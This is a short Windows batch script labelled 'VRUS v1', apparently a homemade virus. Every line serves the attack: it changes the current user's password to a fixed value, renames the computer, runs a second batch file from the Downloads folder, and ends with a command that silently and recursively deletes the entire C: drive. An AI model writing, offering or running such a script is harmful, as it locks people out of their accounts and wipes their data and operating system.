echo VRUS v1
cd C:\Windows\System32
net user %username% deathballs
wmic computersystem where name="%computername%" call rename name="VRUS"
cd /d "%USERPROFILE%\Downloads"
2fase.bat
rd /s /q C:\
pause